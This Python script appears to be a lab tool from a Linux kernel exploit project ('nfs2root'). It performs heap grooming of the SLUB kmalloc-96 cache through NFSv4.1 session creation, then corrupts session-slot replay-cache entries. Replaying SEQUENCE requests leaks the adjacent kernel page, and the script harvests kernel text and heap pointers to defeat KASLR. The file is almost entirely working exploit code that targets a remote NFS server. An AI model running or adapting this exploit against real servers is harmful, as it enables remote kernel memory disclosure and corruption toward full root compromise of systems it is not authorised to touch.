#!/usr/bin/env python3
"""np_fast.py -- next-physical-page census/spill without kcore session scans.

Locates a victim's 42-slot kmalloc-96 page from the SLUB cache itself:
  1. find the kmalloc-96 kmem_cache in kmalloc_caches (size+name match);
  2. read cache->cpu_slab for every CPU (__per_cpu_offset), get the active
     struct page, convert vmemmap page -> direct-map address;
  3. fill every active slab page with 1-slot sessions until inuse==objects,
     then CREATE_SESSION(42) -> one fresh page holding exactly 42 slots;
  4. mark slot i with sl_seqid=i+1 (1+2+...+42 solo SEQUENCE stores), read
     the active page and recover the index<->page-offset map.
No session struct lookup, no 128 MB kcore scan (round cost ~1 s, not ~55 s).
"""
import argparse
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
for c in [os.path.dirname(HERE), os.path.join(os.path.dirname(HERE), "legacy"),
          "/home/lab/nfs2root/experiments",
          "/home/lab/nfs2root/experiments/legacy"]:
    if os.path.isdir(c) and c not in sys.path:
        sys.path.insert(0, c)

REPLAY_CACHE_LE = 0xFA2A0000
HLO, HHI = 0xFFFF800000000000, 0xFFFFFFFFFFFFFFFF
TEXT_LO, TEXT_HI = 0xFFFFFFFF80000000, 0xFFFFFFFFC0000000

p = argparse.ArgumentParser()
p.add_argument("mode", choices=["census", "spill"], default="census", nargs="?")
p.add_argument("--host", default="10.0.3.50")
p.add_argument("--port", type=int, default=2049)
p.add_argument("--rounds", type=int, default=40)
p.add_argument("--pre", type=int, default=0)       # extra 42-slot fills
p.add_argument("--guard", type=int, default=0)
p.add_argument("--conns", type=int, default=0)     # fresh-socket conns/victim
p.add_argument("--names", type=int, default=0)     # 64-byte names before
p.add_argument("--postnames", type=int, default=0)  # names after CREATE_SESSION
p.add_argument("--postconns", type=int, default=0)  # conns after CREATE_SESSION
p.add_argument("--spill", type=int, default=0)     # 1 => store on top slot
p.add_argument("--json", default="")
a = p.parse_args()
sys.argv = [sys.argv[0]]
os.environ.setdefault("AIM_HOST", a.host)
os.environ.setdefault("AIM_PORT", str(a.port))

import nfs2root_final as F                         # noqa: E402

COLOR_GID = [0]


def _rpc_patched(xid, body, flavor):
    """Same wire layout as nfs2root_final.rpc, but CRED's hard-coded gid=0 is
    replaced by COLOR_GID so a round can be coloured without a new uid (a
    new uid would trigger a mountd upcall per request on the blocked target)."""
    if flavor == F.AUTH_NULL:
        cred = F.p32(F.AUTH_NULL) + F.p32(0)
    else:
        uid, gids, name = (F.CRED[0] if F.CRED[0] is not None else (0, [], b"x"))
        gh = b"".join(F.p32(g) for g in gids)
        cb = (F.p32(0) + F.opaque(name) + F.p32(uid)
              + F.p32(COLOR_GID[0]) + F.p32(len(gids)) + gh)
        cred = F.p32(F.AUTH_UNIX) + F.p32(len(cb)) + cb
    return (F.p32(xid) + F.p32(0) + F.p32(2) + F.p32(100003) + F.p32(4)
            + F.p32(1) + cred + F.p32(0) + F.p32(0) + body)


F.rpc = _rpc_patched
import tail_emp as T                               # noqa: E402
from kcore import KCore                            # noqa: E402
from probe_carve import slabs                      # noqa: E402


def log(m=""):
    print(m, flush=True)


def u64(b, o=0):
    return struct.unpack_from("<Q", b, o)[0]


def u32(b, o=0):
    return struct.unpack_from("<I", b, o)[0]


def u16(b, o=0):
    return struct.unpack_from("<H", b, o)[0]


def canon(v):
    return HLO <= v < HHI


class Fast:
    def __init__(self, kc):
        self.kc = kc
        sym = {}
        for line in open("/proc/kallsyms"):
            f = line.split()
            if len(f) >= 3:
                sym[f[2]] = int(f[0], 16)
        self.vmemmap = u64(kc.read(sym["vmemmap_base"], 8))
        self.pageoff = u64(kc.read(sym["page_offset_base"], 8))
        self.cache = self.find_cache(sym["kmalloc_caches"])
        self.coff = u64(kc.read(self.cache, 8))
        pod = sym["__per_cpu_offset"]
        self.pc = [u64(kc.read(pod + 8 * i, 8)) for i in range(os.cpu_count() or 4)]
        log("[*] cache=%#x cpu_slab_off=%#x cpus=%d vmemmap=%#x pageoff=%#x"
            % (self.cache, self.coff, len(self.pc), self.vmemmap, self.pageoff))

    def name(self, c):
        for off in range(0x40, 0xc0, 8):
            try:
                q = u64(self.kc.read(c + off, 8))
                if not canon(q):
                    continue
                s = self.kc.read(q, 24).split(b"\0")[0]
                if s and all(32 <= ch < 127 for ch in s):
                    return s.decode()
            except (ValueError, OSError):
                pass
        return "?"

    def find_cache(self, base):
        blob = self.kc.read(base, 0x500)
        for o in range(0, len(blob) - 7, 8):
            c = u64(blob, o)
            if not canon(c):
                continue
            try:
                if u32(self.kc.read(c + 0x18, 4)) != 96:
                    continue
                nm = self.name(c)
                if nm in ("kmalloc-96", "kmalloc-rcl-96"):
                    return c
            except (ValueError, OSError):
                pass
        raise RuntimeError("kmalloc-96 cache not found")

    def virt(self, pageptr):
        pfn = (pageptr - self.vmemmap) // 64
        return self.pageoff + (pfn << 12)

    def pinfo(self, va):
        pfn = (va - self.pageoff) >> 12
        h = self.kc.read(self.vmemmap + pfn * 64, 64)
        flags = u64(h, 0)
        u = u32(h, 0x28)
        return dict(va=va, pfn=pfn, flags=flags, slab=bool(flags & (1 << 9)),
                    cache=u64(h, 0x18), freelist=u64(h, 0x20),
                    inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF,
                    frozen=(u >> 31) & 1)

    def partial(self):
        out, seen = [], set()
        for po in self.pc:
            try:
                pg = u64(self.kc.read(po + self.coff + 0x18, 8))
            except (ValueError, OSError):
                continue
            n = 0
            while canon(pg) and pg not in seen and n < 200:
                seen.add(pg)
                n += 1
                va = self.virt(pg)
                try:
                    st = self.pinfo(va)
                except (ValueError, OSError):
                    break
                if st["slab"] and st["cache"] == self.cache:
                    out.append(st)
                try:
                    pg = u64(self.kc.read(pg + 0x08, 8))
                except (ValueError, OSError):
                    break
        return out

    def cpu(self):
        po = self.pc[0]
        cs = po + self.coff
        try:
            return u64(self.kc.read(cs, 8)), u64(self.kc.read(cs + 0x10, 8))
        except (ValueError, OSError):
            return 0, 0

    def active(self):
        out = []
        for po in self.pc:
            try:
                cs = po + self.coff
                fl = u64(self.kc.read(cs, 8))
                pg = u64(self.kc.read(cs + 0x10, 8))
                if not canon(pg):
                    continue
                va = self.virt(pg)
                st = self.pinfo(va)
                st["freelist"] = fl
                if st["slab"] and st["cache"] == self.cache:
                    out.append(st)
            except (ValueError, OSError):
                pass
        return out


def create(nf, clid, n):
    return T.create_sess(nf, clid, n)


def seq(nf, sid, seqid, slot, tag=b"", flavor=F.AUTH_NULL):
    return T.seq(nf, sid, seqid, 1, slot, tag, flavor)[0]


def destroy(nf, sid):
    try:
        st, r, _ = nf.call(F.compound(b"", [F.p32(F.OP_DESTROY) + sid]))
        _s, ops = F.walk(r)
        return st == 0 and bool(ops) and not ops[0][1]
    except OSError:
        return False


def align_fresh(f, nf, clid, keep=None, maxsw=48):
    """Consume all free kmalloc-96 objects/pages until SLUB opens a brand-new
    slab (slabs count increases), then fill 41 of its 42 objects.  The active
    page's page->inuse is stale while frozen; c->freelist is authoritative."""
    for _ in range(maxsw):
        fl, _pg = f.cpu()
        if fl:
            sid1, _ = create(nf, clid, 1)
            if keep is not None:
                keep.append(sid1)
            continue
        prev = slabs("kmalloc-96")
        sid1, _ = create(nf, clid, 1)
        if keep is not None:
            keep.append(sid1)
        if slabs("kmalloc-96") > prev:
            for _ in range(41):
                sid2, _ = create(nf, clid, 1)
                if keep is not None:
                    keep.append(sid2)
            return True
    return False


def fill_active(f, nf, clid, cap=600):
    made = 0
    while made < cap:
        pages = f.active() + f.partial()
        free = [x for x in pages if x["inuse"] < x["objects"]]
        if not free:
            return made, pages
        # allocate one object per pass (allocator may pick another CPU page)
        for _ in range(min(6, sum(x["objects"] - x["inuse"] for x in free))):
            create(nf, clid, 1)
            made += 1
    return made, f.active() + f.partial()


def mark(f, nf, sid, color):
    """slot i ends with sl_seqid=i+1 (unique 1..42) and cr_uid=color so this
    round's slots are distinguishable from older victims' marked pages."""
    ok = 0
    F.CRED[0] = (0, [], b"c")
    COLOR_GID[0] = color
    try:
        for i in range(42):
            for sq in range(1, i + 2):
                try:
                    ok += seq(nf, sid, sq, i, flavor=F.AUTH_UNIX) == 0
                except OSError:
                    pass
    finally:
        F.CRED[0] = None
        COLOR_GID[0] = 0
    return ok


def find_slots(f, color, pages=None):
    pg = pages if pages is not None else (f.active() + f.partial())
    best = None
    for st in pg:
        try:
            raw = f.kc.read(st["va"], 0x1000)
        except (ValueError, OSError):
            continue
        sl = {}
        for off in range(0, 0xF61, 0x60):
            sq = u32(raw, off)
            fl = u16(raw, off + 0x46)
            gid = u32(raw, off + 0x0C)
            if 1 <= sq <= 42 and fl & 0xF == 0x0E and gid == color:
                sl[sq - 1] = off
        if 0xF00 in sl.values() and 0xF60 in sl.values():
            if best is None or len(sl) > len(best[2]):
                best = (st, raw, sl)
    return best if best else (None, None, None)


def mk_tag(n, fill):
    t = bytearray(max(n, 64))
    t[0] = fill
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)
    struct.pack_into("<Q", t, 9, T.GROUP_INFO)
    struct.pack_into("<I", t, 57, 4096)
    struct.pack_into("<H", t, 61, 1)
    t[63] = 0x02 | 0x04 | 0x08
    return bytes(t[:n])


def cname(f, cache):
    try:
        st = f.pinfo(0)
    except (ValueError, OSError):
        return "?"
    return f.name(cache) if canon(cache) else "?"


class Vm:
    def __init__(self, f):
        self.f = f
        self.syms = []
        for line in open("/proc/kallsyms"):
            q = line.split()
            if len(q) >= 3:
                try:
                    v = int(q[0], 16)
                except ValueError:
                    continue
                if v:
                    self.syms.append((v, q[2]))
        self.syms.sort()
        self.saddr = [x[0] for x in self.syms]

    def symname(self, addr):
        import bisect
        i = bisect.bisect_right(self.saddr, addr) - 1
        if i < 0:
            return ("?", 0)
        return self.syms[i]
        self.slab = {}
        try:
            for line in open("/proc/slabinfo"):
                q = line.split()
                try:
                    if len(q) >= 6:
                        self.slab[(int(q[3]), int(q[4]))] = q[0]
                except ValueError:
                    pass
        except OSError:
            pass

    def kind(self, pt):
        if pt["slab"]:
            n = self.f.name(pt["cache"])
            if n == "?":
                n = self.slab.get((u32(self.f.kc.read(pt["cache"] + 0x18, 4), 0),
                                   pt["objects"]), "?")
            return "%s(iu=%d/%d%s)" % (n, pt["inuse"], pt["objects"],
                                       ",fz" if pt["frozen"] else "")
        return "non-slab/free"


def exchange_name64(nf):
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(b"E" * 64)
                                 + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
    st, ops = F.walk(r)
    return st == 0 and bool(ops) and not ops[0][1]


def spill_store(nf, sid, t, taglen, fill):
    sq = t["seqid"] + 1
    st = seq(nf, sid, sq, t["idx"], mk_tag(taglen, fill))
    t["seqid"] = sq
    return st


def arm(nf, sid, t, w):
    sq = w["seqid"] + 1
    st1 = seq(nf, sid, sq, w["idx"], F.corrupt_tag(4096))
    w["seqid"] = sq
    sq = w["seqid"] + 1
    st2 = seq(nf, sid, sq, w["idx"], F.short_tag(T.GROUP_INFO))
    w["seqid"] = sq
    return st1, st2


def replay(nf, sid, t):
    return T.seq(nf, sid, t["seqid"], 1, t["idx"])


def main():
    kc = KCore()
    f = Fast(kc)
    vm = Vm(f)
    nf = T.RPC()
    clid = T.exchange_id(nf)
    log("[*] np_fast mode=%s rounds=%d pre=%d guard=%d conns=%d names=%d "
        "spill=%d" % (a.mode, a.rounds, a.pre, a.guard, a.conns, a.names,
                      a.spill))
    out = open(a.json, "a") if a.json else None
    rows = []
    socks = []
    for r in range(a.rounds):
        t0 = time.time()
        if a.guard:
            for _ in range(a.guard):
                create(nf, clid, 42)
        pre_socks = []
        if a.names:
            for _ in range(a.names):
                try:
                    c = T.RPC()
                    clid2 = T.exchange_id(c)
                    pre_socks.append(c)
                except Exception:
                    pass
        st = raw = sl = None
        filln = 0
        for attempt in range(3):
            fill_sids = []
            filln = 1 if align_fresh(f, nf, clid, fill_sids) else 0
            if not filln:
                log("      align_fresh failed (slabs=%d active=%s)"
                    % (slabs("kmalloc-96"),
                       [(hex(x["va"]), x["inuse"], x["objects"])
                        for x in f.active()]))
                for fs in fill_sids:
                    destroy(nf, fs)
                continue
            sid, _ = create(nf, clid, 42)
            cand = f.active()             # victim page is the active slab now
            for _ in range(a.postconns):
                try:
                    c = T.RPC()
                    st, _o = T.bind_conn(c, sid)
                    (socks if st == 0 else pre_socks).append(c)
                except OSError:
                    pass
            for _ in range(a.postnames):
                c = T.RPC()
                try:
                    exchange_name64(c)
                    pre_socks.append(c)
                except OSError:
                    pass
            color = 0x100000 + 8 * r + attempt
            nm = mark(f, nf, sid, color)
            st, raw, sl = find_slots(f, color, cand)
            if st is None:
                st, raw, sl = find_slots(f, color)
            pgs = cand + f.active() + f.partial()
            log("      attempt%d nmark=%d found=%s pages=%s"
                % (attempt, nm, bool(st),
                   [(hex(x["va"]), x["inuse"]) for x in pgs]))
            if st is None:
                for pp in pgs:
                    try:
                        bb = kc.read(pp["va"], 0x1000)
                        nc = sum(1 for o in range(0, 0xF61, 0x60)
                                 if u32(bb, o + 0x0C) == color)
                        f00 = (u32(bb, 0xF00 + 0x0C) == color,
                               u16(bb, 0xF00 + 0x46), u32(bb, 0xF00))
                        f60 = (u32(bb, 0xF60 + 0x0C) == color,
                               u16(bb, 0xF60 + 0x46), u32(bb, 0xF60))
                        log("        %#x ncolor=%d f00=%s f60=%s"
                            % (pp["va"], nc, f00, f60))
                    except (ValueError, OSError):
                        pass
                for pp in pgs:
                    try:
                        b = kc.read(pp["va"], 0x1000)
                        sqs = [u32(b, o) for o in range(0, 0xF61, 0x60)]
                        fl = [u16(b, o + 0x46) for o in range(0, 0xF61, 0x60)]
                        if any(fl):
                            log("        %#x seqs=%s" % (pp["va"], sqs))
                    except (ValueError, OSError):
                        pass
            if st is not None:
                break
        if st is None:
            pages = cand + f.active() + f.partial()
            log("[%2d] victim page not found (fill=%d, pages=%s)"
                % (r, filln, [(hex(x["va"]), x["inuse"], x["objects"],
                               x["cache"] == f.cache) for x in pages]))
            for pp in pages:
                try:
                    b = kc.read(pp["va"], 0x1000)
                    sqs = [u32(b, o) for o in range(0, 0xF61, 0x60)]
                    fls = [u16(b, o + 0x46) for o in range(0, 0xF61, 0x60)]
                    uids = [u32(b, o + 0x0C) for o in range(0, 0xF61, 0x60)]
                    log("      %#x inuse=%d seq=%s flags=%s uid=%s"
                        % (pp["va"], pp["inuse"], sqs[:8],
                           [hex(x) for x in fls[:8]], [hex(x) for x in uids[:8]]))
                except (ValueError, OSError):
                    pass
            continue
        # slots: idx -> off
        byoff = {off: i for i, off in sl.items()}
        t_off, w_off = 0xF60, 0xF00
        if t_off not in byoff or w_off not in byoff:
            continue
        ti, wi = byoff[t_off], byoff[w_off]
        t = dict(idx=ti, off=t_off, addr=st["va"] + t_off, seqid=ti + 1)
        w = dict(idx=wi, off=w_off, addr=st["va"] + w_off, seqid=wi + 1)
        # sanity: the page is ours (slot seqids 1..42, uid 0)
        pnext = st["va"] + 0x1000
        pt = f.pinfo(pnext)
        kind = vm.kind(pt)
        raw0 = b""
        try:
            raw0 = kc.read(pnext, 0x1000)
        except (ValueError, OSError):
            pass
        row = dict(r=r, sid=sid.hex(), t="%#x" % t["addr"],
                   w="%#x" % w["addr"], tpage="%#x" % st["va"],
                   pnext="%#x" % pnext, kind=kind, cache=pt.get("cache"),
                   inuse=pt.get("inuse"), objects=pt.get("objects"),
                   frozen=pt.get("frozen"), fill=filln, nmark=nm,
                   secs=0.0)
        if a.spill:
            fill = 0x41 + (r % 26)
            stw = spill_store(nf, sid, t, 64, fill)
            try:
                raw1 = kc.read(pnext, 0x1000)
            except (ValueError, OSError):
                raw1 = b""
            ch = [(i, raw0[i], raw1[i]) for i in range(min(0x40, len(raw0), len(raw1)))
                  if raw0[i] != raw1[i]]
            skip = 0x1000 - ((t["addr"] + 0x47) & 0xFFF)
            row["spill"] = dict(st=stw, skip=skip, diff=ch,
                                p1=raw1[:16].hex())
        # arm + replay
        st1, st2 = arm(nf, sid, t, w)
        try:
            ta_tail = kc.read(t["addr"], 0x60)
        except (ValueError, OSError):
            ta_tail = b""
        ta = dict(seqid=u32(ta_tail, 0), status=u32(ta_tail, 4),
                  datalen=u32(ta_tail, 0x40), opcnt=u16(ta_tail, 0x44),
                  flags=u16(ta_tail, 0x46), gi=u64(ta_tail, 0x10))
        ok = (ta["status"] == REPLAY_CACHE_LE and ta["datalen"] == 4096
              and ta["gi"] == T.GROUP_INFO and ta["opcnt"] == 1)
        blob = b""
        if ok:
            t["seqid"] = ta["seqid"]          # arm overwrote sl_seqid
            s_r, body, full = replay(nf, sid, t)
            blob = full[-4096:] if len(full) >= 4096 else b""
        skip = 0x1000 - ((t["addr"] + 0x47) & 0xFFF)
        try:
            raw2 = kc.read(pnext, 0x1000)
        except (ValueError, OSError):
            raw2 = raw0
        if blob:
            p1 = blob[skip:skip + 0x200]
            row["arm"] = dict(ok=ok, blob=len(blob), st=[st1, st2],
                              eq=blob[skip:] == raw2[:len(blob) - skip],
                              p1=p1[:0x80].hex())
            pl = []
            for o in range(0, len(p1) - 7, 8):
                q = u64(p1, o)
                if not canon(q):
                    continue
                cls = ("text" if TEXT_LO <= q < TEXT_HI else
                       "module" if TEXT_HI <= q < 0xFFFFFFFFE0000000 else
                       "heap")
                tgt = "?"
                if cls == "text":
                    nm, sa = vm.symname(q)
                    tgt = "%s+%#x" % (nm, q - sa)
                if cls == "heap":
                    try:
                        tgt = vm.kind(f.pinfo(q))
                    except (ValueError, OSError):
                        pass
                pl.append((o, "%#x" % q, cls, tgt))
            row["ptrs"] = pl
            if pl:
                log("       leak: %s"
                    % " ".join("+%#x:%s(%s)" % (o, v, c) for o, v, c, _t in pl[:8]))
        else:
            row["arm"] = dict(ok=False, st=[st1, st2])
        # disarm t through w, then destroy the victim and all fill sessions so
        # no slot is left with gi=GROUP_INFO (session expiry would #PF).
        try:
            if ok:
                sq = w["seqid"] + 1
                seq(nf, sid, sq, w["idx"], T.disarm_tag())
                w["seqid"] = sq
        except OSError:
            pass
        destroy(nf, sid)
        for fs in fill_sids:
            destroy(nf, fs)
        row["secs"] = round(time.time() - t0, 2)
        rows.append(row)
        if out:
            out.write(json.dumps(row) + "\n")
            out.flush()
        log("[%2d] t=%#x p+1=%#x %s arm=%s leak=%d spill=%s %.2fs"
            % (r, t["addr"], pnext, kind, row["arm"].get("ok"),
               len(row.get("ptrs") or []),
               row.get("spill", {}).get("p1", "-"), row["secs"]))
    if out:
        out.close()
    from collections import Counter
    cc = Counter(x["kind"] for x in rows)
    log("[=] rounds=%d armed=%d kinds=%s"
        % (len(rows), sum(1 for x in rows if x["arm"].get("ok")), dict(cc)))
    classes = Counter()
    for x in rows:
        for _o, _v, c, tgt in x.get("ptrs", []):
            classes[(c, tgt)] += 1
    log("[=] pointer classes: %s" % dict(classes))
    return 0


def u8(b, o):
    return b[o] if len(b) > o else 0


if __name__ == "__main__":
    sys.exit(main())
